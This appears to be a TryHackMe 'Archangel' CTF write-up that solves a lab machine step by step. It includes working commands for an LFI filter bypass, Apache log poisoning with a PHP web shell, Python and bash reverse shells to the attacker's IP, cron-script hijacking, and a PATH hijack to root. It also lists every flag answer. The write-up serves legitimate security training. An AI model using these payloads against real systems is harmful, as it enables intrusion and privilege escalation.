# Archangel — TryHackMe Writeup

**Challenge:** Archangel  
**Category:** Linux  
**Difficulty:** Easy  
**Platform:** TryHackMe  
**Room:** [tryhackme.com/room/archangel](https://tryhackme.com/room/archangel)  
**Target OS:** Linux (Ubuntu)  
**Solver:** zham

**Flags:**
- Hostname: `mafialive.thm`
- Flag 1: `thm{f0und_th3_r1ght_h0st_n4m3}`
- Page under development: `test.php`
- Flag 2: `thm{explo1t1ng_lf1}`
- User Flag: `thm{lf1_t0_rc3_1s_tr1cky}`
- User 2 Flag: `thm{h0r1zont4l_pr1v1l3g3_2sc4ll4t10n_us1ng_cr0n}`
- Root Flag: `thm{p4th_v4r1abl3_expl01tat1ion_f0r_v3rt1c4l_pr1v1l3g3_3sc4ll4t10n}`

---

## Description

"A well known security solutions company seems to be doing some testing on their live machine. Best time to exploit it."

This is a Linux web machine that involves finding a hidden virtual hostname, exploiting a Local File Inclusion (LFI) vulnerability, poisoning Apache logs to get a reverse shell, abusing a cron job for horizontal privilege escalation, and finally using a SUID binary with PATH hijacking to get root.

---

## Prerequisites

- Kali Linux
- TryHackMe VPN connected
- Tools: `nmap`, `curl`, `gobuster`, `nc` (netcat)

---

## Step 1: Connect to TryHackMe VPN

Before doing anything, connect to the TryHackMe VPN or you won't reach the target machine.

```bash
sudo openvpn /media/sf_downloads/ap-south-1-mimikatzhi-regular.ovpn
```

Wait until you see:
```
Initialization Sequence Completed
```

Keep this terminal open. Open a new terminal for the next steps.

---

## Step 2: Scan the Target (Nmap)

**What is Nmap?** Nmap is a tool that scans a target IP to find out which ports (services) are open. Think of it like knocking on every door in a building to see which ones open.

```bash
nmap -sV -sC 10.48.177.215
```

**Result:**
```
22/tcp open  ssh     OpenSSH 7.6p1
80/tcp open  http    Apache httpd 2.4.29
```

**What we found:**
- Port 80 — A website is running (HTTP)
- Port 22 — SSH is open (for later when we get credentials)

---

## Step 3: Find the Hidden Hostname

**What is a hostname?** Instead of visiting `http://10.48.177.215`, websites often have a name like `google.com`. The same IP can serve different websites depending on what hostname you use.

First, let's look at the website's source code to find clues:

```bash
curl http://10.48.177.215 | grep -i "mail"
```

**Result:**
```html
<strong>Send us a mail:</strong> support@mafialive.thm
```

The email address `support@mafialive.thm` reveals the hostname! The domain part (`mafialive.thm`) is what we need.

**Why does this matter?** When we visit the IP directly we get the default Wavefire website. But when we use the hostname `mafialive.thm`, the server shows us a completely different hidden website!

Now add it to `/etc/hosts` so our computer knows to connect to that IP when we type that hostname:

```bash
sudo nano /etc/hosts
```

Add this line:
```
10.48.177.215    mafialive.thm
```

Save with **Ctrl+O → Enter → Ctrl+X**

Now visit it:
```bash
curl http://mafialive.thm
```

**Result:**
```html
<h1>UNDER DEVELOPMENT</h1>
thm{f0und_th3_r1ght_h0st_n4m3}
```

✅ **Hostname: `mafialive.thm`**  
✅ **FLAG 1: `thm{f0und_th3_r1ght_h0st_n4m3}`**

---

## Step 4: Find the Hidden Page (Gobuster)

**What is Gobuster?** It's a tool that tries thousands of common filenames against a website to find hidden pages. Like trying every key on a keyring to see which doors open.

```bash
gobuster dir -u http://mafialive.thm -w /usr/share/wordlists/dirb/common.txt -x php
```

**What the flags mean:**
- `dir` — directory/file bruteforce mode
- `-u` — the target URL
- `-w` — the wordlist (list of filenames to try)
- `-x php` — also try every word with `.php` extension

**Result:**
```
/test.php    (Status: 200)
/robots.txt  (Status: 200)
```

Status 200 means the page EXISTS. `test.php` is our target!

Visit it:
```bash
curl http://mafialive.thm/test.php
```

It shows a page that says "Test Page. Not to be Deployed" — exactly what the question asked for!

✅ **Page under development: `test.php`**

---

## Step 5: Exploit LFI to Read test.php Source Code

**What is LFI?** The page has a `?view=` parameter that includes files. It's supposed to only include files inside `/var/www/html/development_testing/` but we can trick it.

The URL looks like:
```
http://mafialive.thm/test.php?view=/var/www/html/development_testing/mrrobot.php
```

We use a **PHP filter wrapper** to read the source code of `test.php` itself. Without the filter, PHP would just execute the file. The filter converts it to base64 first so PHP can't run it — we just see the raw code.

```bash
curl "http://mafialive.thm/test.php?view=php://filter/convert.base64-encode/resource=/var/www/html/development_testing/test.php"
```

This outputs a base64 blob. Decode it and grep for the flag:

```bash
echo "CQo8IURPQ1RZ....(base64 blob)" | base64 -d | grep -i flag
```

**Result:**
```php
//FLAG: thm{explo1t1ng_lf1}
```

The flag was hidden as a PHP comment inside the source code — only visible when you read the raw source!

✅ **FLAG 2: `thm{explo1t1ng_lf1}`**

---

## Step 6: LFI + Log Poisoning = Remote Code Execution

**The Plan:**
1. Apache saves every visitor's request in a log file at `/var/log/apache2/access.log`
2. The log saves the **User-Agent** (the browser name) of every visitor
3. We send a request with PHP code as our User-Agent — it gets saved in the log
4. We use LFI to include the log file — PHP executes our injected code!

**Step 1 — Inject PHP into the log:**
```bash
curl -s http://mafialive.thm/ -A "<?php system(\$_GET['cmd']); ?>"
```
`-A` sets the User-Agent. We're putting PHP code in there!

**Step 2 — Verify RCE by reading the log via LFI:**
```bash
curl "http://mafialive.thm/test.php?view=/var/www/html/development_testing/..//..//..//..//var/log/apache2/access.log&cmd=id"
```

**Why the weird path?** The LFI filter blocks `../..` but allows `//..//` — same thing, different way to write it!

**Result (inside the log output):**
```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

We have Remote Code Execution as `www-data`! 🎯

---

## Step 7: Get a Reverse Shell

**What is a Reverse Shell?** Instead of us connecting to the target, we make the target connect back to us. This bypasses firewalls.

**Step 1 — Start a listener on your Kali** (waits for the connection):
```bash
nc -lvnp 4444
```

**Step 2 — Send the reverse shell payload** (in a new terminal):
```bash
curl -g "http://mafialive.thm/test.php?view=/var/www/html/development_testing/..//..//..//..//var/log/apache2/access.log&cmd=python3+-c+'import+socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"192.168.250.115\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'"
```

Replace `192.168.250.115` with your own VPN IP (`ip addr show tun0 | grep inet`).

The `-g` flag disables curl's globbing so brackets `[]` don't cause errors.

**Back in the nc listener terminal:**
```
connect to [192.168.250.115] from (UNKNOWN) [10.48.177.215]
/bin/sh: 0: can't access tty
$
```

We have a shell! Upgrade it to a proper bash shell:
```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

Get the user flag:
```bash
cd /home/archangel
cat user.txt
```

**Result:**
```
thm{lf1_t0_rc3_1s_tr1cky}
```

✅ **User Flag: `thm{lf1_t0_rc3_1s_tr1cky}`**

---

## Step 8: Horizontal Privilege Escalation via Cron Job

**What is horizontal privesc?** Moving from one user (`www-data`) to another user (`archangel`) — same level, different account.

Check scheduled cron jobs:
```bash
cat /etc/crontab
```

**Result:**
```
*/1 * * * *   archangel /opt/helloworld.sh
```

Every minute, the system runs `/opt/helloworld.sh` as the user `archangel`!

Check if we can edit it:
```bash
ls -la /opt/helloworld.sh
```

**Result:**
```
-rwxrwxrwx 1 archangel archangel  /opt/helloworld.sh
```

`rwxrwxrwx` means EVERYONE can read, write, and execute it — we can edit it!

**Inject a reverse shell into the script:**
```bash
echo "bash -i >& /dev/tcp/192.168.250.115/5555 0>&1" >> /opt/helloworld.sh
```

`>>` appends to the file (doesn't overwrite). Now set up a new listener:
```bash
nc -lvnp 5555
```

Wait up to 1 minute for the cron job to run. When it fires:
```
connect to [192.168.250.115] from (UNKNOWN) [10.48.177.215]
archangel@ubuntu:~$
```

Get User 2 flag:
```bash
cat /home/archangel/secret/user2.txt
```

**Result:**
```
thm{h0r1zont4l_pr1v1l3g3_2sc4ll4t10n_us1ng_cr0n}
```

✅ **User 2 Flag: `thm{h0r1zont4l_pr1v1l3g3_2sc4ll4t10n_us1ng_cr0n}`**

---

## Step 9: Vertical Privilege Escalation via PATH Hijacking

**What is vertical privesc?** Moving from a normal user (`archangel`) up to the most powerful user (`root`).

Find SUID binaries (programs that run as root):
```bash
find / -perm -4000 -type f 2>/dev/null
```

**Interesting result:**
```
/home/archangel/secret/backup
```

Check what this binary does:
```bash
strings /home/archangel/secret/backup
```

**Key line in the output:**
```
cp /home/user/archangel/myfiles/* /opt/backupfiles
```

It calls `cp` without the full path (`/bin/cp`). This is the vulnerability!

**Why is this a problem?** Linux finds commands by searching directories in the `PATH` variable in order. If we create a fake `cp` in `/tmp` and put `/tmp` FIRST in PATH, Linux will run our fake `cp` instead of the real one — and since the binary runs as root, our fake `cp` runs as root too!

**Create a fake `cp` that spawns a root shell:**
```bash
cd /tmp
echo "/bin/bash -p" > cp
chmod +x cp
export PATH=/tmp:$PATH
```

**Run the SUID binary:**
```bash
/home/archangel/secret/backup
```

**Check who we are:**
```bash
whoami
```

**Result:**
```
root
```

Get the root flag:
```bash
cat /root/root.txt
```

**Result:**
```
thm{p4th_v4r1abl3_expl01tat1ion_f0r_v3rt1c4l_pr1v1l3g3_3sc4ll4t10n}
```

✅ **Root Flag: `thm{p4th_v4r1abl3_expl01tat1ion_f0r_v3rt1c4l_pr1v1l3g3_3sc4ll4t10n}`**

---

## All Flags Summary

| Flag | Location | Value |
|------|----------|-------|
| Hostname | Email in page source | `mafialive.thm` |
| Flag 1 | Visiting `http://mafialive.thm` | `thm{f0und_th3_r1ght_h0st_n4m3}` |
| Page under dev | Gobuster scan | `test.php` |
| Flag 2 | PHP filter LFI → base64 decode | `thm{explo1t1ng_lf1}` |
| User Flag | `/home/archangel/user.txt` | `thm{lf1_t0_rc3_1s_tr1cky}` |
| User 2 Flag | `/home/archangel/secret/user2.txt` | `thm{h0r1zont4l_pr1v1l3g3_2sc4ll4t10n_us1ng_cr0n}` |
| Root Flag | `/root/root.txt` | `thm{p4th_v4r1abl3_expl01tat1ion_f0r_v3rt1c4l_pr1v1l3g3_3sc4ll4t10n}` |

---

## Attack Chain Summary

```
Nmap → port 80 (Apache) + port 22 (SSH)
   ↓
curl IP → find email → hostname: mafialive.thm
   ↓
Add to /etc/hosts → visit mafialive.thm → Flag 1
   ↓
Gobuster → find test.php (page under development)
   ↓
PHP filter LFI → base64 decode source → Flag 2 in comment
   ↓
LFI to read /etc/passwd → confirm path traversal works
   ↓
Log Poisoning → inject PHP in User-Agent → stored in access.log
   ↓
LFI + log → RCE as www-data → reverse shell
   ↓
/etc/crontab → helloworld.sh runs as archangel every minute
   ↓
helloworld.sh is world-writable → inject reverse shell
   ↓
Shell as archangel → User 2 Flag
   ↓
SUID backup binary → calls cp without full path
   ↓
PATH hijack → fake cp in /tmp → run backup → ROOT!
   ↓
cat /root/root.txt → Root Flag
```

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Scan for open ports and services |
| `curl` | Send HTTP requests, read web pages |
| `gobuster` | Brute force hidden files and directories |
| `nc (netcat)` | Listen for incoming reverse shell connections |
| `base64` | Decode the PHP source code from LFI output |

---

## Key Takeaways

1. **Always read the page source** — hostnames, emails, and hints are often hidden in HTML comments or contact details
2. **Answer format is a hint** — `****.***` (8 chars with dot) immediately tells you the answer length
3. **Gobuster finds hidden pages** — status 200 means the page exists; always scan with `-x php` on PHP sites
4. **PHP filter bypasses execution** — `php://filter/convert.base64-encode` lets you read PHP source without running it
5. **Log poisoning needs two steps** — first inject PHP into the log via User-Agent, then trigger it via LFI
6. **World-writable scripts are dangerous** — `-rwxrwxrwx` on a cron script means any user can hijack it
7. **SUID + relative paths = PATH hijack** — always run `strings` on SUID binaries to check for commands without full paths
8. **`>>` appends, `>` overwrites** — use `>>` when adding to a script so you don't break existing content
9. **`-g` flag in curl** — needed when URL contains `[]` brackets to prevent curl from interpreting them as ranges
10. **Upgrade your shell** — always run `python3 -c 'import pty;pty.spawn("/bin/bash")'` after getting a basic shell for a better experience
